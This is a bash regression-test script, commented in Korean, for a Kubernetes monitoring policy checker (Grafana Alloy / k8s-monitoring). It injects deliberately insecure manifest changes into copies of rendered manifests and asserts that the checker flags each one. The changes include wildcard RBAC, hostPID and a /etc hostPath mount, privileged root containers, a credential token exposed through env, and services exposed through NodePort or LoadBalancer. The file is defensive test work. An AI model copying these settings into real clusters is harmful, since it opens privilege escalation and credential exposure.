MON_KSM="$MON_L Deployment/monitoring/k8s-monitoring-kube-state-metrics"
MON_CMM="$MON_L ConfigMap/monitoring/k8s-monitoring-alloy-metrics"
MON_CML="$MON_L ConfigMap/monitoring/k8s-monitoring-alloy-logs"
MON_RI="$MON_L ConfigMap/monitoring/k8s-monitoring-release-info"
MON_OK="+[PASS] 17 MON — $MON_L:"
MON_NO='-[PASS] 17 MON'
MON_NOF='-[FAIL] 17.'
MON_T=''
mon_tree() { # <사례> [es] → 전역 MON_T(사본 루트 — tests/.tmp/mon/<사례>). es면 ES 픽스처도 복사한다
  MON_T="$TMP/mon/$1"
  mkdir -p "$MON_T/platform/monitoring" || return 1
  cp -- "$MON_FIXT/platform/monitoring/kustomization.yaml" "$MON_FIXT/platform/monitoring/render.yaml" "$MON_T/platform/monitoring/" || return 1
  if [[ ${2:-} == es ]]; then cp -R -- "$MON_FIXES/secrets" "$MON_FIXES/platform" "$MON_T/" || return 1; fi
}
mon_mut() { # <yq 식> — 사본 render.yaml에 yq -i 변이(문서마다 · select로 고른 문서만 바뀐다)
  yq -i "$1" "$MON_T/platform/monitoring/render.yaml"
}
mon_add() { # <파일(사본 루트 기준)> <내용> — 덧붙인다(파일이 없으면 만든다)
  mkdir -p "$(dirname "$MON_T/$1")" && printf '%s\n' "$2" >> "$MON_T/$1"
}
mon_case() { # <사례> <준비 함수 | -> <es | -> [단언...] — 필터 밖이면 건너뜀 · 준비 실패 = fail_case · kustomize가 없으면 「도구 없음」 단언
  local name=$1 prep=$2 es=$3; shift 3
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  if ! mon_tree "$name" "$es" || { [[ $prep != - ]] && ! "$prep"; }; then fail_case "$name" "사본 트리(tests/.tmp/mon/$name) 준비 · 변이 실패"; return 0; fi
  command -v kustomize >/dev/null 2>&1 || set -- '+[SKIP] 17 MON — 도구 없음(kustomize)'
  run_case "$name" "$MON_T" 1 "$@"
}
# 통과 꼴 — 렌더 사본 그대로(values 대조 0 · 차트 tgz 대조 0)
mon_case mon-ok - - "$MON_OK" '+객체 23 정확(ns monitoring)' '+values 대조 0' '+CR spec = 판별 기록값(4.5.0 둘)' \
  '+토큰 전송 보안 12 = 기록' '+디텍터 컴포넌트 7 = 기록' "$MON_NOF"
# ⓪ 렌더 · Alloy CR · release-info 판 · Alloy 설정 판독(fail-closed)
mon_p_cr_none() { mon_mut 'select(.kind != "Alloy")'; }
mon_p_cr_missing() { mon_mut 'select((.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | not)'; }
mon_p_cr_dup() { mon_add platform/monitoring/render.yaml "$(printf -- '---\n%s' "$(yq 'select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .metadata.namespace = "kube-system"' "$MON_T/platform/monitoring/render.yaml")")"; }
mon_p_ri() { mon_mut 'select((.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-release-info") | not)'; }
mon_p_cfg() { mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-logs") | .data["config.alloy"]) += "\nunclosed \"x\" {\n"'; }
mon_case mon-cr-none mon_p_cr_none - "+[PASS] 17 MON — $MON_L: Alloy CR 0개 — 부분 트리(픽스처)라 대상 없음" "$MON_NOF"
mon_case mon-cr-missing mon_p_cr_missing - "+[FAIL] 17.0 MON-render — $MON_L: Alloy k8s-monitoring-alloy-metrics 없음" "$MON_NO"
mon_case mon-cr-dup mon_p_cr_dup - "+[FAIL] 17.0 MON-render — $MON_L: Alloy k8s-monitoring-alloy-logs 2개" "$MON_NO"
mon_case mon-ri-missing mon_p_ri - "+[FAIL] 17.0 MON-render — $MON_L: 차트 판" "$MON_NO"
mon_case mon-cfg-unclosed mon_p_cfg - "+[FAIL] 17.0 MON-render — $MON_CML: Alloy 설정 판독 실패" "$MON_NO"
# ⓪ 차트 캐시(계약 ⓪ 「charts/ 캐시 규칙은 검사 16 ⓪과 같다」 — 공용 chart_cache_ok): tracked = 사본 트리를 Git 저장소로 두고 charts/ 아래 파일 하나를 인덱스에 ·
#   untracked = 같은 트리 · 인덱스에 넣지 않음(통과) · unreadable = GIT_DIR이 없는 경로(추적 여부를 모르면 실패). 렌더 사본 트리라 helm 0(규칙은 「추적 파일 0」).
mon_cache_case() { # <사례> <tracked|untracked|unreadable>
  local name=$1 mode=$2
  local -a extra=()
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  if ! mon_tree "$name" - || ! mkdir -p "$MON_T/platform/monitoring/charts/k8s-monitoring-4.5.0/k8s-monitoring" \
     || ! printf 'name: k8s-monitoring\nversion: 4.5.0\n' > "$MON_T/platform/monitoring/charts/k8s-monitoring-4.5.0/k8s-monitoring/Chart.yaml"; then
    fail_case "$name" '사본 트리(tests/.tmp/mon) 준비 실패'; return 0
  fi
  case $mode in
    tracked)
      if ! git -C "$MON_T" init -q || ! git -C "$MON_T" -c core.autocrlf=false add -f -- platform/monitoring/charts/k8s-monitoring-4.5.0/k8s-monitoring/Chart.yaml; then
        fail_case "$name" '사본 트리 Git 인덱스 준비 실패'; return 0
      fi
      extra=("+[FAIL] 17.0 MON-render — platform/monitoring/charts: Git 인덱스에 추적 파일이 있다" "$MON_NO") ;;
    untracked)
      if ! git -C "$MON_T" init -q; then fail_case "$name" '사본 트리 git init 실패'; return 0; fi
      extra=("$MON_OK" '-[FAIL] 17.0 MON-render — platform/monitoring/charts') ;;
    unreadable)
      extra=(--env "GIT_DIR=$MON_T/no-such-git-dir" "+[FAIL] 17.0 MON-render — platform/monitoring/charts: Git 인덱스를 읽을 수 없어" "$MON_NO") ;;
  esac
  run_case "$name" "$MON_T" 1 "${extra[@]}"
}
mon_cache_case mon-chart-cache-tracked tracked
mon_cache_case mon-chart-cache-untracked untracked
mon_cache_case mon-chart-cache-unreadable unreadable
# ① 이미지 — 렌더 컨테이너(digest 꼴 · 기록값) · Alloy CR spec.image · spec.configReloader.image
mon_p_image() {
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.containers[0].image) = "quay.io/prometheus/node-exporter:v1.12.1"' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.template.spec.containers[0].image) = "registry.k8s.io/kube-state-metrics/kube-state-metrics:v2.20.0@sha256:1111111111111111111111111111111111111111111111111111111111111111"' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec.image.repository) = "docker.io/grafana/alloy"' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.image.tag) = "v1.19.0"' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec.configReloader.image.tag) = "v0.91.0"'
}
mon_case mon-image mon_p_image - "+[FAIL] 17.1 MON-image — $MON_DS: 컨테이너 'node-exporter' image" \
  "+[FAIL] 17.1 MON-image — $MON_KSM: 컨테이너 'kube-state-metrics' image" "+[FAIL] 17.1 MON-image — $MON_CRL: spec.image" \
  "+[FAIL] 17.1 MON-image — $MON_CRM: spec.image" "+[FAIL] 17.1 MON-image — $MON_CRL: spec.configReloader.image" "$MON_NO"
# ② 자격 · 목적지 — 렌더 Secret · ExternalSecret 0 · Alloy 설정 remote.kubernetes.secret 블록의 name · namespace
mon_p_dest() {
  mon_add platform/monitoring/render.yaml $'---\napiVersion: v1\nkind: Secret\nmetadata:\n  name: x-creds\n  namespace: monitoring\nstringData:\n  note: fixture' &&
  mon_add platform/monitoring/render.yaml $'---\napiVersion: external-secrets.io/v1\nkind: ExternalSecret\nmetadata:\n  name: x-es\n  namespace: monitoring\nspec:\n  secretStoreRef: {kind: ClusterSecretStore, name: vault-platform}\n  target: {name: x-es, creationPolicy: Owner}\n  data:\n    - secretKey: k\n      remoteRef: {key: platform/x, property: k}' &&
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) |= sub("name      = \"grafana-cloud-credentials\""; "name      = \"other-creds\"")' &&
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-logs") | .data["config.alloy"]) |= sub("namespace = \"monitoring\""; "namespace = \"default\"")'
}
mon_case mon-dest mon_p_dest - "+[FAIL] 17.2 MON-dest — $MON_L Secret/monitoring/x-creds: Secret" \
  "+[FAIL] 17.2 MON-dest — $MON_L ExternalSecret/monitoring/x-es: ExternalSecret" \
  "+[FAIL] 17.2 MON-dest — $MON_CMM: remote.kubernetes.secret" "+[FAIL] 17.2 MON-dest — $MON_CML: remote.kubernetes.secret" "$MON_NO"
# ② 뒤쪽(저장소 렌더 전체) — target grafana-cloud-credentials인 ExternalSecret: 꼴이 맞으면 통과 · 꼴 · 위치가 다르면 실패
mon_case mon-es-ok - es "$MON_OK" '+ExternalSecret grafana-cloud-credentials 2(렌더' "$MON_NOF"
mon_p_es_bad() {
  local f="$MON_T/secrets/monitoring/externalsecret-grafana-cloud-credentials.yaml"
  yq -i '.spec.data[6].remoteRef.property = "password" | .spec.target.creationPolicy = "Merge" | .spec.dataFrom = [{"extract": {"key": "platform/grafana-cloud"}}]' "$f" &&
  mon_add secrets/data/kustomization.yaml $'apiVersion: kustomize.config.k8s.io/v1beta1\nkind: Kustomization\nresources:\n  - gc-copy.yaml' &&
  mon_add secrets/data/gc-copy.yaml $'apiVersion: external-secrets.io/v1\nkind: ExternalSecret\nmetadata:\n  name: gc-copy\n  namespace: data\nspec:\n  secretStoreRef: {kind: ClusterSecretStore, name: vault-platform}\n  target: {name: grafana-cloud-credentials, creationPolicy: Owner}\n  data:\n    - secretKey: token\n      remoteRef: {key: platform/grafana-cloud, property: token}'
}
mon_case mon-es-bad mon_p_es_bad es "+[FAIL] 17.2 MON-dest — secrets/monitoring (rendered) ExternalSecret/monitoring/grafana-cloud-credentials: ES" \
  "+[FAIL] 17.2 MON-dest — platform/secrets (rendered) ExternalSecret/monitoring/grafana-cloud-credentials: ES" \
  "+[FAIL] 17.2 MON-dest — secrets/data (rendered) ExternalSecret/data/gc-copy: 위치" "$MON_NO"
# ③ 자동 발견 토큰 — 비지 않은 bearer_token_file은 kubelet 계열 셋뿐 · bearer_token · authorization 0
mon_p_token() {
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) |= sub("bearer_token_file = \"\""; "bearer_token_file = \"/var/run/secrets/kubernetes.io/serviceaccount/token\"")' &&
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-logs") | .data["config.alloy"]) += "\nprometheus.scrape \"rogue\" {\n  targets = []\n  bearer_token = \"x\"\n  authorization {\n    type = \"Bearer\"\n  }\n  forward_to = []\n}\n"'
}
mon_case mon-token mon_p_token - "+[FAIL] 17.3 MON-token — $MON_CMM: bearer_token_file" "+[FAIL] 17.3 MON-token — $MON_CML: bearer_token " \
  "+[FAIL] 17.3 MON-token — $MON_CML: authorization" "$MON_NO"
# ④ 권한 — ClusterRole 집합 · 규칙(secrets · *) · KSM --resources · operator WATCH_NAMESPACE · 바인딩 · CR rbac.create · networkPolicy · ingress
mon_p_rbac() {
  mon_mut '(select(.kind == "ClusterRole" and .metadata.name == "k8s-monitoring-alloy") | .rules[0].resources) += ["secrets"]' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.template.spec.containers[0].args[1]) |= sub("--resources=cronjobs"; "--resources=configmaps,cronjobs")' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-alloy-operator") | .spec.template.spec.containers[0].env[0].value) = ""' &&
  mon_mut '(select(.kind == "RoleBinding" and .metadata.name == "k8s-monitoring-alloy-credentials") | .subjects) += [{"kind": "ServiceAccount", "name": "default", "namespace": "monitoring"}]' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.rbac.create) = true' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec.networkPolicy.enabled) = true' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.ingress.enabled) = true' &&
  mon_add platform/monitoring/render.yaml $'---\napiVersion: rbac.authorization.k8s.io/v1\nkind: ClusterRole\nmetadata:\n  name: k8s-monitoring-extra\nrules:\n  - apiGroups: ["*"]\n    resources: ["*"]\n    verbs: ["*"]'
}
mon_case mon-rbac mon_p_rbac - "+[FAIL] 17.4 MON-rbac — $MON_L ClusterRole/k8s-monitoring-alloy: 규칙" \
  "+[FAIL] 17.4 MON-rbac — $MON_L ClusterRole/k8s-monitoring-alloy: secrets" "+[FAIL] 17.4 MON-rbac — $MON_L ClusterRole/k8s-monitoring-extra: ClusterRole 집합" \
  "+[FAIL] 17.4 MON-rbac — $MON_L ClusterRole/k8s-monitoring-extra: 리소스 *" "+[FAIL] 17.4 MON-rbac — $MON_L ClusterRole/k8s-monitoring-extra: 동사 *" \
  "+[FAIL] 17.4 MON-rbac — $MON_KSM: 컨테이너 'kube-state-metrics' --resources" "+[FAIL] 17.4 MON-rbac — $MON_OP: WATCH_NAMESPACE" \
  "+[FAIL] 17.4 MON-rbac — $MON_L RoleBinding/monitoring/k8s-monitoring-alloy-credentials: 바인딩" \
  "+[FAIL] 17.4 MON-rbac — $MON_CRM: spec.rbac.create" "+[FAIL] 17.4 MON-rbac — $MON_CRL: spec.networkPolicy" \
  "+[FAIL] 17.4 MON-rbac — $MON_CRM: spec.ingress" "$MON_NO"
# ⑤ 호스트 접근 — node-exporter(hostPID · 마운트 · mountPropagation) · 그 밖 파드(hostNetwork · hostPath) · CR mounts · controller
mon_p_host() {
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.hostPID) = true' &&
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.containers[0].volumeMounts[3].readOnly) = false' &&
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.containers[0].volumeMounts[2].mountPropagation) = "Bidirectional"' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.template.spec.hostNetwork) = true' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-alloy-operator") | .spec.template.spec.volumes) = [{"name": "etc", "hostPath": {"path": "/etc"}}]' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec.alloy.mounts.dockercontainers) = true' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.controller.hostNetwork) = true'
}
mon_case mon-host mon_p_host - "+[FAIL] 17.5 MON-host — $MON_DS: 파드 hostPID" "+[FAIL] 17.5 MON-host — $MON_DS: 마운트" \
  "+[FAIL] 17.5 MON-host — $MON_DS: mountPropagation" "+[FAIL] 17.5 MON-host — $MON_KSM: 파드 hostNetwork" \
  "+[FAIL] 17.5 MON-host — $MON_OP: hostPath" "+[FAIL] 17.5 MON-host — $MON_CRL: spec.alloy.mounts" \
  "+[FAIL] 17.5 MON-host — $MON_CRM: spec.controller" "$MON_NO"
# ⑥ 컨테이너 강화 — 렌더 컨테이너 · node-exporter 특칙 · CR securityContext · enableReporting · configReloader.securityContext
mon_p_sc() {
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-alloy-operator") | .spec.template.spec.containers[0].securityContext.allowPrivilegeEscalation) = true' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.template.spec.containers[0].securityContext.capabilities.add) = ["NET_RAW"]' &&
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.containers[0].securityContext) |= (del(.capabilities) | .readOnlyRootFilesystem = false)' &&
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.securityContext.runAsUser) = 0' &&
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.automountServiceAccountToken) = true' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.alloy.securityContext.capabilities.add) += ["NET_RAW"]' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec.alloy.enableReporting) = true' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.configReloader.securityContext) = {"runAsUser": 0}'
}
mon_case mon-sc mon_p_sc - "+[FAIL] 17.6 MON-sc — $MON_OP: 컨테이너 'alloy-operator' securityContext.allowPrivilegeEscalation" \
  "+[FAIL] 17.6 MON-sc — $MON_KSM: 컨테이너 'kube-state-metrics' securityContext.capabilities.add" \
  "+[FAIL] 17.6 MON-sc — $MON_DS: 컨테이너 'node-exporter' securityContext.capabilities.drop" \
  "+[FAIL] 17.6 MON-sc — $MON_DS: 컨테이너 'node-exporter' securityContext.readOnlyRootFilesystem" \
  "+[FAIL] 17.6 MON-sc — $MON_DS: 컨테이너 'node-exporter' runAsUser" "+[FAIL] 17.6 MON-sc — $MON_DS: 파드 automountServiceAccountToken" \
  "+[FAIL] 17.6 MON-sc — $MON_CRM: spec.alloy.securityContext" "+[FAIL] 17.6 MON-sc — $MON_CRL: spec.alloy.enableReporting" \
  "+[FAIL] 17.6 MON-sc — $MON_CRM: spec.configReloader.securityContext" "$MON_NO"
# ⑦ 배치 — CR type · replicas · nodeSelector · Deployment replicas · nodeSelector · DaemonSet nodeSelector
mon_p_place() {
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.controller) |= (.type = "deployment" | .replicas = 2)' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec.controller.nodeSelector.role) = "platform"' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-alloy-operator") | .spec.template.spec.nodeSelector.role) = "platform"' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.replicas) = 2' &&
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.nodeSelector.role) = "data"'
}
mon_case mon-place mon_p_place - "+[FAIL] 17.7 MON-place — $MON_CRM: spec.controller.type" "+[FAIL] 17.7 MON-place — $MON_CRM: spec.controller.replicas" \
  "+[FAIL] 17.7 MON-place — $MON_CRL: spec.controller.nodeSelector" "+[FAIL] 17.7 MON-place — $MON_OP: nodeSelector" \
  "+[FAIL] 17.7 MON-place — $MON_KSM: replicas" "+[FAIL] 17.7 MON-place — $MON_DS: nodeSelector" "$MON_NO"
# ⑧ 포트 · 노출 — CR extraPorts · Service 노출 필드
mon_p_port() {
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.alloy.extraPorts) += [{"name": "zipkin", "port": 9411, "targetPort": 9411, "protocol": "TCP"}]' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec.alloy.extraPorts) = [{"name": "otlp-grpc", "port": 4317, "targetPort": 4317, "protocol": "TCP"}]' &&
  mon_mut '(select(.kind == "Service" and .metadata.name == "k8s-monitoring-node-exporter") | .spec) |= (.type = "NodePort" | .ports[0].nodePort = 30910)' &&
  mon_mut '(select(.kind == "Service" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.externalIPs) = ["203.0.113.10"]'
}
mon_case mon-port mon_p_port - "+[FAIL] 17.8 MON-port — $MON_CRM: spec.alloy.extraPorts" "+[FAIL] 17.8 MON-port — $MON_CRL: spec.alloy.extraPorts" \
  "+[FAIL] 17.8 MON-port — $MON_L Service/monitoring/k8s-monitoring-node-exporter: spec.type" \
  "+[FAIL] 17.8 MON-port — $MON_L Service/monitoring/k8s-monitoring-node-exporter: 포트 'metrics' nodePort" \
  "+[FAIL] 17.8 MON-port — $MON_L Service/monitoring/k8s-monitoring-kube-state-metrics: spec.externalIPs" "$MON_NO"
# ⑨ 훅 0 — 객체 · 파드 템플릿 어노테이션 · Job(제거 훅 꼴 — helm-chart-toolbox-kubectl 이미지는 ①이 · 객체는 ⑫가 함께 잡는다)
mon_p_hook() {
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-alloy-operator") | .metadata.annotations["helm.sh/hook"]) = "post-install"' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.template.metadata.annotations["argocd.argoproj.io/hook"]) = "PreSync"' &&
  mon_add platform/monitoring/render.yaml $'---\napiVersion: batch/v1\nkind: Job\nmetadata:\n  name: k8s-monitoring-remove\n  namespace: monitoring\nspec:\n  template:\n    spec:\n      restartPolicy: Never\n      automountServiceAccountToken: false\n      securityContext: {runAsNonRoot: true}\n      containers:\n        - name: kubectl\n          image: ghcr.io/grafana/helm-chart-toolbox-kubectl:0.1.2@sha256:2222222222222222222222222222222222222222222222222222222222222222\n          securityContext: {allowPrivilegeEscalation: false, capabilities: {drop: [ALL]}}'
}
mon_case mon-hook mon_p_hook - "+[FAIL] 17.9 MON-hook — $MON_OP: 어노테이션 'helm.sh/hook'" \
  "+[FAIL] 17.9 MON-hook — $MON_KSM: 파드 템플릿 어노테이션 'argocd.argoproj.io/hook'" "+[FAIL] 17.9 MON-hook — $MON_L Job/monitoring/k8s-monitoring-remove: Job" \
  "+[FAIL] 17.1 MON-image — $MON_L Job/monitoring/k8s-monitoring-remove: 컨테이너 'kubectl' image — helm-chart-toolbox-kubectl" \
  "+[FAIL] 17.12 MON-objects — $MON_L Job/monitoring/k8s-monitoring-remove: 객체 집합" "$MON_NO"
# ⑩ CRD — 정확히 alloys 하나 · 삭제 보호 어노테이션
mon_p_crd() {
  mon_mut '(select(.kind == "CustomResourceDefinition") | .metadata.annotations) |= del(.["argocd.argoproj.io/sync-options"])' &&
  mon_add platform/monitoring/render.yaml $'---\napiVersion: apiextensions.k8s.io/v1\nkind: CustomResourceDefinition\nmetadata:\n  name: podlogs.monitoring.grafana.com\n  annotations:\n    argocd.argoproj.io/sync-options: Delete=false,Prune=false\nspec:\n  group: monitoring.grafana.com\n  names: {kind: PodLogs, plural: podlogs, singular: podlogs, listKind: PodLogsList}\n  scope: Namespaced\n  versions:\n    - name: v1alpha2\n      served: true\n      storage: true\n      schema:\n        openAPIV3Schema: {type: object, x-kubernetes-preserve-unknown-fields: true}'
}
mon_case mon-crd mon_p_crd - "+[FAIL] 17.10 MON-crd — $MON_L CustomResourceDefinition/alloys.collectors.grafana.com: argocd.argoproj.io/sync-options" \
  "+[FAIL] 17.10 MON-crd — $MON_L CustomResourceDefinition/podlogs.monitoring.grafana.com: CRD 집합" "$MON_NO"
# ⑪ 기능 범위 — release-info feature · collector · Alloy 설정 prometheus.operator.* 0
mon_p_feature() {
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-release-info") | .data["self-reporting-metric.prom"]) |= (sub("kind=\"daemonset\", name=\"alloy-logs\""; "kind=\"deployment\", name=\"alloy-logs\"") | sub("# HELP grafana_kubernetes_monitoring_collector_info"; "grafana_kubernetes_monitoring_feature_info{feature=\"clusterEvents\", version=\"1.0.0\"} 1\n# HELP grafana_kubernetes_monitoring_collector_info"))' &&
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) += "\nprometheus.operator.servicemonitors \"rogue\" {\n  forward_to = []\n}\n"'
}
mon_case mon-feature mon_p_feature - "+[FAIL] 17.11 MON-feature — $MON_RI: feature" "+[FAIL] 17.11 MON-feature — $MON_RI: collector" \
  "+[FAIL] 17.11 MON-feature — $MON_CMM: prometheus.operator" "$MON_NO"
# ⑫ 렌더 객체 — 집합 밖 · ns · 빠짐 · 클러스터 범위 객체의 ns
mon_p_objects() {
  mon_add platform/monitoring/render.yaml $'---\napiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: k8s-monitoring-extra\n  namespace: monitoring\ndata:\n  a: b' &&
  mon_mut '(select(.kind == "Service" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .metadata.namespace) = "kube-system"' &&
  mon_mut 'select((.kind == "ServiceAccount" and .metadata.name == "k8s-monitoring-node-exporter") | not)' &&
  mon_mut '(select(.kind == "ClusterRole" and .metadata.name == "k8s-monitoring-alloy") | .metadata.namespace) = "monitoring"'
}
mon_case mon-objects mon_p_objects - "+[FAIL] 17.12 MON-objects — $MON_L ConfigMap/monitoring/k8s-monitoring-extra: 객체 집합" \
  "+[FAIL] 17.12 MON-objects — $MON_L Service/kube-system/k8s-monitoring-kube-state-metrics: metadata.namespace" \
  "+[FAIL] 17.12 MON-objects — $MON_L ServiceAccount/monitoring/k8s-monitoring-node-exporter: 없음" \
  "+[FAIL] 17.12 MON-objects — $MON_L ClusterRole/monitoring/k8s-monitoring-alloy: metadata.namespace" "$MON_NO"
# ⑬ 저장소 렌더 전체 — Alloy CR · CRD · 정적 RBAC 이름 · Alloy SA 주체 바인딩은 platform/monitoring 렌더에만(대상 없음에서도 돈다)
MON_ROGUE=$'apiVersion: collectors.grafana.com/v1alpha1\nkind: Alloy\nmetadata:\n  name: rogue\n  namespace: identity\nspec: {}\n---\napiVersion: rbac.authorization.k8s.io/v1\nkind: RoleBinding\nmetadata:\n  name: rogue-rb\n  namespace: identity\nroleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: view}\nsubjects:\n  - {kind: ServiceAccount, name: k8s-monitoring-alloy-metrics, namespace: monitoring}\n---\napiVersion: rbac.authorization.k8s.io/v1\nkind: ClusterRole\nmetadata:\n  name: k8s-monitoring-alloy\nrules: []\n---\napiVersion: rbac.authorization.k8s.io/v1\nkind: Role\nmetadata:\n  name: k8s-monitoring-alloy-operator\n  namespace: identity\nrules: []\n---\napiVersion: rbac.authorization.k8s.io/v1\nkind: ClusterRoleBinding\nmetadata:\n  name: rogue-op-crb\nroleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: view}\nsubjects:\n  - {kind: ServiceAccount, name: k8s-monitoring-alloy-operator, namespace: monitoring}'
mon_p_scope() {
  mon_add platform/openfga/kustomization.yaml $'apiVersion: kustomize.config.k8s.io/v1beta1\nkind: Kustomization\nresources:\n  - extra.yaml' &&
  mon_add platform/openfga/extra.yaml "$MON_ROGUE"
}
mon_p_scope_nodir() { rm -rf -- "${MON_T:?}/platform/monitoring" && mon_p_scope; }
MON_FGA='platform/openfga (rendered)'
mon_case mon-scope mon_p_scope - "+[FAIL] 17.13 MON-scope — $MON_FGA Alloy/identity/rogue:" "+[FAIL] 17.13 MON-scope — $MON_FGA RoleBinding/identity/rogue-rb:" \
  "+[FAIL] 17.13 MON-scope — $MON_FGA ClusterRole/k8s-monitoring-alloy:" "+[FAIL] 17.13 MON-scope — $MON_FGA Role/identity/k8s-monitoring-alloy-operator:" \
  "+[FAIL] 17.13 MON-scope — $MON_FGA ClusterRoleBinding/rogue-op-crb: 주체 ServiceAccount monitoring/k8s-monitoring-alloy-operator" "$MON_NO"
mon_case mon-scope-nodir mon_p_scope_nodir - "+[FAIL] 17.13 MON-scope — $MON_FGA Alloy/identity/rogue:" \
  "+[FAIL] 17.13 MON-scope — $MON_FGA RoleBinding/identity/rogue-rb:" "$MON_NO"
# --- (T098 보정 2026-12-15 — 리뷰 r1) 리뷰 A · B의 변이(fo1–fo6 · mut1 · mut2)와 빈자리(F8 · F9)를 사례로 고정한다. 변이 글은 리뷰어 스크래치
#   (.superpowers/t098/review-a/repo/cases/fo* · review-b/mut*.sh — 모노레포)의 것을 새 렌더 사본(23 문서) 위에 다시 적용한 꼴이다.
# ⑫ CR spec — 판별 기록값(글자) · 키 집합(계약): fo1 · mut1(extraContainers · initContainers · podSecurityContext · serviceAccount · configMap) ·
#   fo3(dnsPolicy · extraArgs · envFrom) · mut1(extraEnv secretKeyRef) · mut2(service LoadBalancer)
mon_p_crspec() {
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.controller) |= (.extraContainers = [{"name": "x", "image": "busybox:latest", "securityContext": {"privileged": true, "runAsUser": 0}}] | .initContainers = [{"name": "i", "image": "alpine", "command": ["sh", "-c", "id"]}] | .podSecurityContext = {"seccompProfile": {"type": "Unconfined"}} | .dnsPolicy = "ClusterFirstWithHostNet")' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec) |= (.serviceAccount = {"create": false, "name": "k8s-monitoring-alloy-operator"} | .alloy.configMap = {"create": true, "name": "evil-config", "content": "logging { level = \"debug\" }"})' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec) |= (.service = {"type": "LoadBalancer"} | .alloy.extraEnv = [{"name": "X", "valueFrom": {"secretKeyRef": {"name": "grafana-cloud-credentials", "key": "token"}}}] | .alloy.envFrom = [{"secretRef": {"name": "grafana-cloud-credentials"}}] | .alloy.extraArgs = ["--stability.level=experimental"])'
}
mon_case mon-crspec mon_p_crspec - "+[FAIL] 17.12 MON-objects — $MON_CRM: spec ≠ 판별 기록값" "+[FAIL] 17.12 MON-objects — $MON_CRL: spec ≠ 판별 기록값" \
  "+[FAIL] 17.12 MON-objects — $MON_CRM: spec 키" "+[FAIL] 17.12 MON-objects — $MON_CRM: spec.alloy 키" "+[FAIL] 17.12 MON-objects — $MON_CRM: spec.controller 키" \
  "+[FAIL] 17.12 MON-objects — $MON_CRL: spec 키" "+[FAIL] 17.12 MON-objects — $MON_CRL: spec.alloy.configMap" "$MON_NO"
